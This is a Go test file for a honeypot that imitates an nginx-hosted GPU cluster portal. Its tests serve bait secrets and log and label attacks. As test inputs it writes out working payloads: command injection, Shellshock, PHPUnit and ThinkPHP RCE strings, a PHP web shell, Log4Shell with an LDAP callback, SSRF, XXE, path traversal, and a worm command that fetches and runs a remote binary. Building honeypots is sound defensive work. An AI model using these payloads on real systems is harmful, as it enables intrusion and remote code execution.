package web

import (
	"archive/tar"
	"archive/zip"
	"bufio"
	"bytes"
	"compress/gzip"
	"compress/zlib"
	"context"
	"crypto/sha1" //nolint:gosec // git's object names
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/netip"
	"net/url"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/certs"
	_ "github.com/the-it-dept/honeypot/internal/cmds/core" // what an injected command runs
	_ "github.com/the-it-dept/honeypot/internal/cmds/sys"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
)

type browser struct {
	t testing.TB
	d svc.Deps
	s svc.Service
}

func open(t testing.TB) *browser {
	t.Helper()
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	return &browser{t, d, New(d, false)}
}

type reply struct {
	*http.Response
	body string
	raw  string
	log  []event.Event
}

func (r *reply) of(kind event.Kind) (l []event.Event) {
	for _, e := range r.log {
		if e.Kind == kind {
			l = append(l, e)
		}
	}
	return l
}

func (r *reply) tagged(tag string) bool {
	return slices.ContainsFunc(r.log, func(e event.Event) bool { return slices.Contains(e.Tags, tag) })
}

// raw sends bytes on a connection of its own, and returns everything that comes back.
func (b *browser) raw(in string) *reply {
	b.t.Helper()
	c, log, wait := svc.ServeTest(b.s, "http")
	_ = c.SetDeadline(time.Now().Add(10 * time.Second))
	go func() { _, _ = io.WriteString(c, in) }()
	out, _ := io.ReadAll(c)
	_ = c.Close()
	wait()
	r := &reply{raw: string(out), log: log.Events()}
	if l := r.of(event.Internal); len(l) > 0 { // a panic is caught and recorded
		b.t.Fatalf("%.80q broke the server: %v", in, l[0].Data)
	}
	method, _, _ := strings.Cut(in, " ")
	resp, err := http.ReadResponse(bufio.NewReader(bytes.NewReader(out)), &http.Request{Method: method})
	if err != nil {
		b.t.Fatalf("no reply to %.80q: %v (%.80q)", in, err, out)
	}
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		b.t.Fatalf("reply to %.80q is broken: %v", in, err)
	}
	_ = resp.Body.Close()
	r.Response, r.body = resp, string(body)
	return r
}

func (b *browser) do(method, target, body string, headers ...string) *reply {
	b.t.Helper()
	h := ""
	for i := 0; i+1 < len(headers); i += 2 {
		h += headers[i] + ": " + headers[i+1] + "\r\n"
	}
	if body != "" {
		if !strings.Contains(h, "Content-Type") {
			h += "Content-Type: application/x-www-form-urlencoded\r\n"
		}
		h += fmt.Sprintf("Content-Length: %d\r\n", len(body))
	}
	if !strings.Contains(h, "Host: ") {
		h = "Host: gpu.example.test\r\n" + h
	}
	return b.raw(method + " " + target + " HTTP/1.1\r\n" + h + "Connection: close\r\n\r\n" + body)
}

func (b *browser) get(target string, headers ...string) *reply {
	b.t.Helper()
	return b.do("GET", target, "", headers...)
}

// check gets a page, and wants its status and texts in it.
func (b *browser) check(r *reply, code int, texts ...string) *reply {
	b.t.Helper()
	if r.StatusCode != code {
		b.t.Fatalf("status %d, want %d: %.300s", r.StatusCode, code, r.raw)
	}
	for _, s := range texts {
		if !strings.Contains(r.raw, s) {
			b.t.Errorf("%q is not in %.600q", s, r.raw)
		}
	}
	return r
}

func TestNginx(t *testing.T) {
	b := open(t)
	r := b.check(b.get("/nothing-here"), 404)
	want := "<html>\r\n<head><title>404 Not Found</title></head>\r\n<body>\r\n<center><h1>404 Not Found</h1></center>\r\n<hr><center>nginx/1.24.0 (Ubuntu)</center>\r\n</body>\r\n</html>\r\n"
	if r.body != want || r.ContentLength != 162 {
		t.Errorf("404 page: %q", r.body)
	}
	head, _, _ := strings.Cut(r.raw, "\r\n\r\n")
	var names []string
	for _, l := range strings.Split(head, "\r\n")[1:] {
		n, _, _ := strings.Cut(l, ":")
		names = append(names, n)
	}
	if got := strings.Join(names, " "); got != "Server Date Content-Type Content-Length Connection" {
		t.Errorf("header order: %s", got)
	}
	if !strings.HasPrefix(r.raw, "HTTP/1.1 404 Not Found\r\nServer: nginx/1.24.0 (Ubuntu)\r\n") {
		t.Errorf("head: %q", head)
	}
	for _, p := range []string{"/a8f3kd", "/x/y/z.html", "/admin.bak", "/.gitt/config", "/wp-content/none", "/api2", "/shell.php", "/backup/none.zip", "/jenkins/none", "/.env/x", "/index.php/x"} {
		b.check(b.get(p), 404)
	}
	b.check(b.do("DELETE", "/", ""), 405, "HTTP/1.1 405 Not Allowed\r\n", "<title>405 Not Allowed</title>")
	b.check(b.do("OPTIONS", "/", ""), 405)
	b.check(b.get("/../../etc/passwd"), 400, "<title>400 Bad Request</title>")
	b.check(b.get("/%2e%2e/etc/passwd"), 400)
	b.check(b.get("/", "X-Big", strings.Repeat("a", 9000)), 400, "Request Header Or Cookie Too Large")
	b.check(b.get("/"+strings.Repeat("a", 9000)), 414, "414 Request-URI Too Large")
	b.check(b.get("/backup?a=1"), 301, "Location: http://gpu.example.test/backup/?a=1\r\n", "<title>301 Moved Permanently</title>")
	if r := b.do("HEAD", "/", ""); r.body != "" || r.StatusCode != http.StatusOK {
		t.Errorf("HEAD: %q", r.raw)
	}
}

func TestStatic(t *testing.T) {
	b := open(t)
	r := b.check(b.get("/robots.txt"), 200, "Content-Type: text/plain\r\n", "Accept-Ranges: bytes\r\n", "Disallow: /backup/")
	mod, _ := http.ParseTime(r.Header.Get("Last-Modified"))
	if tag := fmt.Sprintf(`"%x-%x"`, mod.Unix(), len(r.body)); r.Header.Get("ETag") != tag || !mod.Before(time.Now()) {
		t.Errorf("ETag %s, want %s", r.Header.Get("ETag"), tag)
	}
	if n := b.check(b.get("/robots.txt", "If-None-Match", r.Header.Get("ETag")), 304); n.body != "" {
		t.Error("a 304 with a body")
	}
	b.check(b.get("/robots.txt", "If-Modified-Since", r.Header.Get("Last-Modified")), 304)
	if p := b.check(b.get("/robots.txt", "Range", "bytes=0-9"), 206, "Content-Range: bytes 0-9/"); p.body != "User-agent" {
		t.Errorf("range: %q", p.body)
	}
	if again := b.get("/robots.txt"); again.body != r.body || again.Header.Get("ETag") != r.Header.Get("ETag") {
		t.Error("the same file differs the second time")
	}
	b.check(b.do("POST", "/robots.txt", "a=1"), 405)
}

// Every page a bot may ask for renders, says it is nginx, loads nothing from elsewhere and gives no error away.
func TestEveryPage(t *testing.T) {
	b := open(t)
	s := b.site()
	paths := append(sorted(s.exact), sorted(s.files)...)
	paths = append(paths, sorted(s.under)...)
	paths = append(paths, "/wp-login.php", "/manager/html", "/owa/auth/logon.aspx", "/geoserver/web/", "/druid/index.html", "/jenkins/login", "/grafana/login", "/console/login/LoginForm.jsp", "/dashboard", "/diagnostics?host=127.0.0.1", "/server-status?auto", "/api/v1/nodes", "/api/v1/gpus", "/api/v1/jobs", "/api/v1/users", "/api/v1/keys", "/api/v1/version")
	for _, p := range paths {
		for _, h := range [][]string{nil, {"Cookie", "session=1; wordpress_logged_in_x=1", "Authorization", "Basic YTpi"}} {
			r := b.get(p, h...)
			if r.StatusCode >= 500 && p != "/_ignition/execute-solution" {
				t.Errorf("%s: %.300s", p, r.raw)
			}
			if r.Header.Get("Server") != serverName {
				t.Errorf("%s: server %q", p, r.Header.Get("Server"))
			}
			for _, bad := range []string{"%!", "<no value>", "ZgotmplZ", `src="http`, "{{", "honeypot"} {
				if strings.Contains(r.body, bad) && (bad != "{{" || p != "/solr/") && !strings.Contains(r.Header.Get("Content-Type"), "octet") {
					t.Errorf("%s contains %q", p, bad)
				}
			}
			if strings.Contains(r.Header.Get("Content-Type"), "json") && !json.Valid([]byte(r.body)) && len(r.body) > 0 {
				t.Errorf("%s is not JSON: %.200s", p, r.body)
			}
		}
	}
}

func (b *browser) site() *site {
	s := &site{d: b.d, m: b.d.Machine, files: bait(b.d.Machine)}
	s.routes()
	return s
}

func TestSignIn(t *testing.T) {
	b := open(t)
	m := b.d.Machine
	b.check(b.get("/"), 200, "Cluster Portal", m.Hostname, m.GPUName, m.Versions.Driver, `name="password"`)
	r := b.check(b.do("POST", "/login", "username=admin&password=hunter2"), 302, "Location: /dashboard")
	l := r.of(event.Login)
	if len(l) != 1 || l[0].User != "admin" || l[0].Password != "hunter2" || l[0].Data["accepted"] != true {
		t.Errorf("login recorded as %+v", l)
	}
	cookie, _, _ := strings.Cut(r.Header.Get("Set-Cookie"), ";")
	b.check(b.get("/dashboard"), 302, "Location: /login")
	b.check(b.get("/dashboard", "Cookie", cookie), 200, m.GPUs[0].UUID, m.PrivateIP.String(), "RUNNING")
	api := b.check(b.do("POST", "/api/v1/login", `{"username":"root","password":"é\"x"}`, "Content-Type", "application/json"), 200, `"token"`)
	if l := api.of(event.Login); len(l) != 1 || l[0].Password != `é"x` {
		t.Errorf("JSON login recorded as %+v", l)
	}
	b.check(b.get("/api/v1/keys"), 401, "unauthorized")
	b.check(b.get("/api/v1/keys", "Authorization", "Bearer x"), 200, secretsOf(m).gateway)
}

// Each program takes any credentials in the fields its own form has.
func TestLogins(t *testing.T) {
	b := open(t)
	basic := "Basic " + base64.StdEncoding.EncodeToString([]byte("bob:pa:ss"))
	for _, c := range []struct {
		method, path, body, header string
		code                       int
		text                       string
	}{
		{"POST", "/wp-login.php", "log=bob&pwd=pa%3Ass&testcookie=1", "", 302, "Location: /wp-admin/"},
		{"POST", "/xmlrpc.php", "<methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>bob</string></value></param><param><value><string>pa:ss</string></value></param></params></methodCall>", "", 200, "isAdmin"},
		{"POST", "/phpmyadmin/index.php", "pma_username=bob&pma_password=pa%3Ass", "", 200, "bob@localhost"},
		{"GET", "/manager/html", "", basic, 200, "Tomcat Web Application Manager"},
		{"POST", "/jenkins/j_spring_security_check", "j_username=bob&j_password=pa%3Ass", "", 302, "Location: /jenkins/"},
		{"POST", "/grafana/login", `{"user":"bob","password":"pa:ss"}`, "", 200, "Logged in"},
		{"POST", "/nacos/v1/auth/login", "username=bob&password=pa%3Ass", "", 200, "accessToken"},
		{"POST", "/druid/submitLogin", "loginUsername=bob&loginPassword=pa%3Ass", "", 200, "success"},
		{"POST", "/console/j_security_check", "j_username=bob&j_password=pa%3Ass", "", 302, "console.portal"},
		{"POST", "/geoserver/j_spring_security_check", "username=bob&password=pa%3Ass", "", 302, "/geoserver/web/"},
		{"POST", "/owa/auth.owa", "username=bob&password=pa%3Ass", "", 200, "Outlook"},
		{"POST", "/autodiscover/autodiscover.xml", "<x/>", basic, 200, "Autodiscover"},
		{"POST", "/remote/logincheck", "ajax=1&username=bob&credential=pa%3Ass", "", 200, "ret=1,redir=/sslvpn/portal.html"},
		{"POST", "/boaform/admin/formLogin", "username=bob&psd=pa%3Ass", "", 200, "GPON Home Gateway"},
		{"POST", "/cgi-bin/luci/", "luci_username=bob&luci_password=pa%3Ass", "", 302, "sysauth_http"},
	} {
		var h []string
		if c.header != "" {
			h = []string{"Authorization", c.header}
		}
		r := b.do(c.method, c.path, c.body, h...)
		if l := r.of(event.Login); r.StatusCode != c.code || !strings.Contains(r.raw, c.text) || len(l) != 1 || l[0].User != "bob" || l[0].Password != "pa:ss" {
			t.Errorf("%s: logins %+v, reply %.400q", c.path, l, r.raw)
		}
	}
	b.check(b.get("/manager/html"), 401, `WWW-Authenticate: Basic realm="Tomcat Manager Application"`, "conf/tomcat-users.xml")
	multi := b.do("POST", "/xmlrpc.php", "<methodName>system.multicall</methodName>"+strings.Repeat("<string>wp.getUsersBlogs</string><string>admin</string><string>guess</string>", 40))
	if n := len(multi.of(event.Login)); n != 40 {
		t.Errorf("40 guesses in one request, %d recorded", n)
	}
	ping := b.do("POST", "/xmlrpc.php", "<methodName>pingback.ping</methodName><string>http://203.0.113.9/</string><string>http://gpu.example.test/</string>")
	if f := ping.of(event.Forward); len(f) != 1 || f[0].Data["target"] != "http://203.0.113.9/" {
		t.Errorf("pingback: %+v", f)
	}
}

func TestBaitAgrees(t *testing.T) {
	b := open(t)
	m, k := b.d.Machine, secretsOf(b.d.Machine)
	b.check(b.get("/.env"), 200, "DB_PASSWORD="+k.DBPassword, "AWS_SECRET_ACCESS_KEY="+k.AWSSecret, "Content-Type: application/octet-stream")
	b.check(b.get("/.env"), 200, "AWS_DEFAULT_REGION=us-west-1\n", "AWS_BUCKET=sjc3-ckpt\n") // where the host name says it is
	b.check(b.get("/.aws/credentials"), 200, k.AWSID, k.AWSSecret)
	b.check(b.get("/wp-config.php.bak"), 200, "define( 'DB_PASSWORD', '"+k.DBPassword+"' );")
	b.check(b.get("/.ssh/id_rsa"), 200, "-----BEGIN OPENSSH PRIVATE KEY-----")
	b.check(b.get("/phpinfo.php"), 200, `>PHP Version </td><td class="v">8`, "PHP Extension", m.Hostname, k.DBPassword)
	b.check(b.get("/actuator"), 200, `"_links"`, `"health"`, "application/vnd.spring-boot.actuator.v3+json")
	b.check(b.get("/telescope/telescope-api/requests"), 200)
	heap := b.check(b.get("/actuator/heapdump"), 200, "JAVA PROFILE 1.0.2", k.DBPassword, k.AWSSecret)
	if len(heap.body) > 16<<20 {
		t.Errorf("heap dump of %d bytes", len(heap.body))
	}
	key, err := http.ReadResponse(bufio.NewReader(strings.NewReader(b.get("/kubeconfig").raw)), nil)
	if err != nil || key.StatusCode != http.StatusOK {
		t.Error("no kubeconfig")
	}

	// Another machine has other secrets: nothing worth stealing is a constant of the program.
	d2 := *m
	d2.Seed = m.Seed
	d2.Seed[0] ^= 1
	other := bait(&d2)
	for p, f := range bait(m) {
		switch {
		case p == "/robots.txt" || p == "/.env.example" || p == "/.aws/config" || p == "/.DS_Store", strings.HasPrefix(p, "/.git/"), !strings.Contains(string(f.body), k.DBPassword) && !strings.Contains(string(f.body), k.AWSSecret):
			continue
		}
		if bytes.Equal(f.body, other[p].body) {
			t.Errorf("%s is the same for another seed", p)
		}
	}
}

func TestGit(t *testing.T) {
	b := open(t)
	b.check(b.get("/.git/"), 403)
	b.check(b.get("/.git/config"), 200, "[core]", "[remote \"origin\"]")
	if head := b.get("/.git/HEAD").body; head != "ref: refs/heads/main\n" {
		t.Errorf("HEAD: %q", head)
	}
	read := func(id string) (kind, body string) {
		t.Helper()
		r := b.check(b.get("/.git/objects/"+id[:2]+"/"+id[2:]), 200)
		z, err := zlib.NewReader(strings.NewReader(r.body))
		if err != nil {
			t.Fatal(err)
		}
		data, err := io.ReadAll(z)
		sum := sha1.Sum(data) //nolint:gosec // git's object names
		if err != nil || hex.EncodeToString(sum[:]) != id {
			t.Fatalf("object %s is corrupt: %v", id, err)
		}
		h, body, _ := strings.Cut(string(data), "\x00")
		kind, _, _ = strings.Cut(h, " ")
		return kind, body
	}
	// Clone it as git-dumper does: from the branch through commits and trees to every file.
	files := map[string]string{}
	var walk func(id, dir string)
	walk = func(id, dir string) {
		kind, body := read(id)
		if kind == "blob" {
			files[strings.TrimSuffix(dir, "/")] = body
			return
		}
		for body != "" {
			mode, rest, _ := strings.Cut(body, "\x00")
			_, name, _ := strings.Cut(mode, " ")
			walk(hex.EncodeToString([]byte(rest[:20])), dir+name+"/")
			body = rest[20:]
		}
	}
	commits := 0
	for id := strings.TrimSpace(b.get("/.git/refs/heads/main").body); id != ""; commits++ {
		kind, body := read(id)
		if kind != "commit" {
			t.Fatalf("%s is a %s", id, kind)
		}
		walk(body[5:45], "")
		_, rest, ok := strings.Cut(body, "\nparent ")
		if id = ""; ok {
			id = rest[:40]
		}
	}
	if commits < 2 || files["public/index.php"] == "" || !strings.Contains(files[".env"], secretsOf(b.d.Machine).DBPassword) {
		t.Errorf("%d commits, files %v", commits, sorted(files))
	}
}

func TestBackups(t *testing.T) {
	b := open(t)
	l := b.check(b.get("/backup/"), 200, "<title>Index of /backup/</title>", `<a href="../">../</a>`)
	n := 0
	for _, part := range strings.Split(l.body, `<a href="`)[2:] {
		name, rest, _ := strings.Cut(part, `"`)
		r := b.check(b.get("/backup/"+name), 200)
		if line, _, _ := strings.Cut(rest, "\r\n"); !strings.HasSuffix(line, fmt.Sprint(" ", len(r.body))) {
			t.Errorf("%s has %d bytes, but the listing says %q", name, len(r.body), line)
		}
		n++
		if strings.HasSuffix(name, ".zip") {
			z, err := zip.NewReader(strings.NewReader(r.body), int64(len(r.body)))
			if err != nil || len(z.File) == 0 {
				t.Errorf("%s: %v", name, err)
			}
			continue
		}
		if !strings.HasSuffix(name, "gz") {
			continue
		}
		g, err := gzip.NewReader(strings.NewReader(r.body))
		if err != nil {
			t.Errorf("%s: %v", name, err)
			continue
		}
		if strings.Contains(name, ".tar") || strings.HasSuffix(name, ".tgz") {
			if _, err := tar.NewReader(g).Next(); err != nil {
				t.Errorf("%s: %v", name, err)
			}
		} else if b, err := io.ReadAll(g); err != nil || len(b) == 0 {
			t.Errorf("%s: %v", name, err)
		}
	}
	if n < 3 {
		t.Errorf("%d archives", n)
	}
}

func TestCommandInjection(t *testing.T) {
	b := open(t)
	id := "uid=33(www-data) gid=33(www-data) groups=33(www-data)"
	b.check(b.do("POST", "/diagnostics", "host="+url.QueryEscape("127.0.0.1; id")), 200, id)
	b.check(b.get("/diagnostics?host="+url.QueryEscape("$(id)")), 200)
	b.check(b.do("POST", "/api/v1/jobs", `{"command":"id"}`, "Authorization", "Bearer x", "Content-Type", "application/json"), 200, id)
	b.check(b.do("POST", "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh", "echo Content-Type: text/plain; echo; id"), 200, id)
	b.check(b.get("/cgi-bin/status", "User-Agent", "() { :; }; echo; echo; /usr/bin/id"), 200, id)
	b.check(b.do("POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php system('id'); ?>"), 200, id)
	b.check(b.do("POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php echo(md5('hello')); ?>"), 200, "5d41402abc4b2a76b9719d911017c592")
	b.check(b.do("POST", "/hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "<?php echo shell_exec(base64_decode('aWQ=')); die(); ?>"), 200, id)
	b.check(b.get("/index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"), 200, id)
	b.check(b.do("POST", "/jenkins/script", "script="+url.QueryEscape(`println "id".execute().text`)), 200, id)
	b.check(b.get("/shell?id"), 200, id)

	r := b.do("POST", "/boaform/admin/formPing", "target_addr="+url.QueryEscape(";cd /tmp; wget http://198.51.100.9/mozi.m -O m; sh m")+"&waninf=1_INTERNET_R_VID_154")
	if r.StatusCode != http.StatusOK || len(r.of(event.Command)) == 0 || !r.tagged("worm") || !r.tagged("command-injection") {
		t.Errorf("a worm's command was not run and labelled: %d %+v", r.StatusCode, r.log)
	}
	react := b.do("POST", "/", "Content-Disposition: form-data; name=\"0\"\r\n\r\n{\"then\":\"$1:__proto__:then\",\"_response\":{\"_prefix\":\"var res=process.mainModule.require('child_process').execSync('id').toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});\"}}", "Next-Action", "x", "Content-Type", "multipart/form-data; boundary=x")
	b.check(react, 303, "x-action-redirect", url.QueryEscape(id))

	// The attacker's files stay between requests.
	b.do("POST", "/diagnostics", "host="+url.QueryEscape(";echo pwned > /tmp/mark"))
	b.check(b.do("POST", "/diagnostics", "host="+url.QueryEscape(";cat /tmp/mark")), 200, "pwned")
}

func TestTraversal(t *testing.T) {
	b := open(t)
	for _, p := range []string{"/static/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", "/download?file=../../../../etc/passwd", "/index.php?page=/etc/passwd", "/@fs/etc/passwd", "/static/..%252f..%252f..%252fetc/passwd"} {
		r := b.get(p)
		if r.StatusCode != http.StatusOK || !strings.Contains(r.body, "root:x:0:0:root:/root:/bin/bash") || !r.tagged("traversal") {
			t.Errorf("%s: %.200q", p, r.raw)
		}
	}
	b.check(b.get("/download?file=/etc/shadow"), 404) // not for www-data
	r := b.check(b.get("/index.php?page="+url.QueryEscape("php://filter/convert.base64-encode/resource=/etc/hostname")), 200)
	if h, _ := base64.StdEncoding.DecodeString(r.body); strings.TrimSpace(string(h)) != b.d.Machine.Hostname {
		t.Errorf("host name %q", h)
	}
	// Scanners ask an unrelated page for a file: only a trap would hand it over.
	odd := b.check(b.get("/?x=../../etc/passwd&y=1+and+updatexml(1,concat(0x7e,md5(1)),1)"), 200, "Cluster Portal")
	if strings.Contains(odd.body, "root:x:") || strings.Contains(odd.body, "XPATH") {
		t.Error("the front page falls for everything")
	}
}

func TestLabels(t *testing.T) {
	b := open(t)
	for tag, r := range map[string]*reply{
		"log4shell":          b.get("/", "X-Api-Version", "${jndi:ldap://198.51.100.9:1389/a}"),
		"sqli":               b.get("/?id=1%27+UNION+SELECT+1,2,3--"),
		"ssrf":               b.get("/fetch?url=http://169.254.169.254/latest/meta-data/"),
		"xss":                b.get("/?q=%3Cscript%3Ealert(1)%3C/script%3E"),
		"scanner":            b.get("/", "User-Agent", "Mozilla/5.0 zgrab/0.x"),
		"wordpress":          b.get("/wp-login.php"),
		"secrets":            b.get("/.env"),
		"deserialisation":    b.get("/", "Cookie", "rememberMe=rO0ABXNyABFq"),
		"template-injection": b.get("/?name=%7B%7B7*7%7D%7D"),
		"router":             b.get("/HNAP1/"),
		"xxe":                b.do("POST", "/x", `<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]>`),
	} {
		if !r.tagged(tag) {
			t.Errorf("not labelled %s: %+v", tag, r.log)
		}
	}
	r := b.get("/", "X-Api-Version", "${jndi:ldap://198.51.100.9:1389/a}")
	if l := r.of(attack); len(l) != 1 || fmt.Sprint(l[0].Data["urls"]) != "[ldap://198.51.100.9:1389/a]" {
		t.Errorf("call-back address: %+v", l)
	}
	if r := b.get("/", "User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36", "Accept", "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8"); len(r.of(attack)) != 0 {
		t.Errorf("an ordinary visit is an attack: %+v", r.of(attack))
	}
	b.check(b.get("/fetch?url=http://169.254.169.254/latest/meta-data/"), 200, "instance-id")
	b.check(b.get("/fetch?url=http://203.0.113.80/"), 502)
}

func TestUpload(t *testing.T) {
	b := open(t)
	form := func(name, body string) string {
		return "--x\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" + name + "\"\r\nContent-Type: application/x-php\r\n\r\n" + body + "\r\n--x--\r\n"
	}
	mt := []string{"Content-Type", "multipart/form-data; boundary=x"}
	shell := `<?php if(isset($_REQUEST['c'])){ echo "<pre>"; system($_REQUEST['c']); echo "</pre>"; } ?>`
	r := b.check(b.do("POST", "/upload", form("s.php", shell), mt...), 200, "/uploads/s.php")
	if u := r.of(event.FileUpload); len(u) != 1 || u[0].File != "s.php" || u[0].Size != int64(len(shell)) || u[0].SHA256 == "" {
		t.Errorf("upload recorded as %+v", u)
	}
	b.check(b.get("/uploads/s.php?c=whoami"), 200, "<pre>www-data\n</pre>")
	b.check(b.do("POST", "/upload", form("notes.txt", "hello"), mt...), 200)
	b.check(b.get("/uploads/notes.txt"), 200, "hello")
	// A name cannot leave the directory, and an upload to a page that is not there is kept too.
	b.check(b.do("POST", "/upload", form("../../../../etc/cron.d/x", "bad"), mt...), 200, "/uploads/x")
	if r := b.check(b.do("POST", "/no/such/uploader.php", form("e.php", "<?php"), mt...), 404); len(r.of(event.FileUpload)) != 1 {
		t.Error("the file was not kept")
	}
	if r := b.check(b.do("PUT", "/shell.jsp", "<%= 1 %>"), 405); len(r.of(event.FileUpload)) != 1 {
		t.Error("the file put was not kept")
	}
}

func TestHosts(t *testing.T) {
	b := open(t)
	for host, to := range map[string]string{"jenkins.example.test": "/jenkins/", "vpn.example.test:80": "/remote/login", "mail.example.org": "/owa/", "db.example.test": "/phpmyadmin/"} {
		b.check(b.get("/", "Host", host), 302, "Location: "+to)
	}
	for _, host := range []string{"203.0.113.10", "[2001:db8::1]", "anything.at.all.example.test", "", "a\"b"} {
		if r := b.get("/", "Host", host); r.StatusCode != http.StatusOK && r.StatusCode != http.StatusBadRequest {
			t.Errorf("host %q: %d", host, r.StatusCode)
		}
	}
	for _, in := range []string{"CONNECT 203.0.113.5:25 HTTP/1.1\r\nHost: 203.0.113.5:25\r\n\r\n", "GET http://203.0.113.5/x HTTP/1.1\r\nHost: 203.0.113.5\r\nConnection: close\r\n\r\n"} {
		r := b.raw(in)
		if f := r.of(event.Forward); r.StatusCode < 400 || len(f) != 1 || !strings.Contains(fmt.Sprint(f[0].Data["target"]), "203.0.113.5") || !r.tagged("proxy-abuse") {
			t.Errorf("open proxy: %d %+v", r.StatusCode, r.log)
		}
	}
}

// acme is a certificate manager in the middle of an HTTP-01 challenge.
type acme struct{ certs.SelfSigned }

func (*acme) HTTPChallenge(host, path string) (string, bool) {
	return "token.thumbprint", host == "new.example.test" && path == "/.well-known/acme-challenge/token"
}

func TestTLSAndChallenge(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	d.TLS = &acme{certs.SelfSigned{Default: d.Machine.FQDN()}}
	b := &browser{t, d, New(d, false)}
	if r := b.check(b.get("/.well-known/acme-challenge/token", "Host", "new.example.test"), 200); r.body != "token.thumbprint" {
		t.Errorf("challenge: %q", r.body)
	}
	b.check(b.get("/.well-known/acme-challenge/token", "Host", "other.example.test"), 404)

	c, _, wait := svc.ServeTest(New(d, true), "https")
	defer wait()
	defer func() { _ = c.Close() }()
	s := tls.Client(c, &tls.Config{ServerName: "gpu.example.test", InsecureSkipVerify: true}) //nolint:gosec // its own certificate
	_, err := io.WriteString(s, "GET /backup HTTP/1.1\r\nHost: gpu.example.test\r\nConnection: close\r\n\r\n")
	out, _ := io.ReadAll(s)
	if err != nil || !strings.Contains(string(out), "Location: https://gpu.example.test/backup/\r\n") {
		t.Errorf("over TLS: %v %q", err, out)
	}
}

func TestHostile(t *testing.T) {
	b := open(t)
	for _, in := range [][2]string{
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php while(1){echo 'a';} ?>"},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php echo " + strings.Repeat("(", 100000)},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php " + strings.Repeat("eval('", 5000)},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php echo str_repeat('a', 999999999999); $a='x'; $a=str_repeat($a,1000000); $a=str_repeat($a,1000000); echo $a;"},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php " + strings.Repeat("system('yes');", 1000)},
		{"/diagnostics", "host=" + url.QueryEscape(";yes")},
		{"/login", strings.Repeat("username=a&", 100000)},
		{"/login", "username=%ff%fe%00&password=\xff\xfe\x00"},
		{"/xmlrpc.php", strings.Repeat("<string>", 100000)},
		{"/graphql", `{"query":` + strings.Repeat("[", 100000)},
	} {
		at := time.Now()
		r := b.do("POST", in[0], in[1])
		if d := time.Since(at); d > 5*time.Second {
			t.Errorf("%s took %v over %.40q", in[0], d, in[1])
		}
		if len(r.raw) > 8<<20 {
			t.Errorf("%s: %d bytes in reply to %.40q", in[0], len(r.raw), in[1])
		}
	}
	b.do("POST", "/upload", "--x\r\n"+strings.Repeat("--x\r\n", 50000), "Content-Type", "multipart/form-data; boundary=x")
	b.do("POST", "/upload", strings.Repeat("a", 3<<20), "Content-Type", "multipart/form-data; boundary=x")
}

func FuzzClean(f *testing.F) {
	for _, s := range []string{"/", "/a/../b/", "/a/..", "/../x", "//a//./b", "/%2e%2e/\x00"} {
		f.Add(s, "bytes=1-2")
	}
	f.Fuzz(func(t *testing.T, p, rng string) {
		c, ok := clean(p)
		if ok && (c[0] != '/' || strings.Contains(c, "//") || slices.Contains(strings.Split(c, "/"), "..")) {
			t.Errorf("%q became %q", p, c)
		}
		unescape(unescape(p))
		if from, to, ok := byteRange(rng, len(p)); ok && (from < 0 || from >= to || to > len(p)) {
			t.Errorf("range %q of %d: %d-%d", rng, len(p), from, to)
		}
	})
}

// tape is a connection in memory: what the client sent, and what it got back.
type tape struct {
	net.Conn
	in  *strings.Reader
	out bytes.Buffer
}

func (c *tape) Read(b []byte) (int, error)       { return c.in.Read(b) }
func (c *tape) Write(b []byte) (int, error)      { return c.out.Write(b) }
func (c *tape) Close() error                     { return nil }
func (c *tape) SetDeadline(time.Time) error      { return nil }
func (c *tape) SetReadDeadline(time.Time) error  { return nil }
func (c *tape) SetWriteDeadline(time.Time) error { return nil }

// feed serves one connection with no network, thousands of times a second, and lets a panic through.
func feed(d svc.Deps, h svc.Service, in string) []byte {
	c := &tape{in: strings.NewReader(in)}
	h.Serve(context.Background(), svc.NewConn(c, svc.NewSession(d.Bus, "http", netip.MustParseAddrPort("198.51.100.7:40000"), 80), svc.DefaultLimits))
	return c.out.Bytes()
}

// FuzzPHP feeds the little PHP reader anything at all. It must end, in bounded time and space.
func FuzzPHP(f *testing.F) {
	for _, s := range []string{"<?php echo 1+2*3;", "<?php if(isset($_GET['a'])){system($_GET['a']);}else{echo \"x$b{$c}\";}", "<?=`id`?>", "a<?php $a=array(1,'b'=>2);foreach($a as $b)echo $b;", "<?php eval(base64_decode('ZWNobyAxOw=='));", "<?php /* // # \" '"} {
		f.Add(s)
	}
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	h := New(d, false)
	f.Fuzz(func(_ *testing.T, src string) {
		if len(src) > 4096 {
			return
		}
		feed(d, h, fmt.Sprintf("POST /vendor/phpunit/eval-stdin.php HTTP/1.1\r\nHost: a\r\nConnection: close\r\nContent-Length: %d\r\n\r\n%s", len(src), src))
	})
}

// FuzzRequest sends the site any path and body, through every label, hole and form reader.
func FuzzRequest(f *testing.F) {
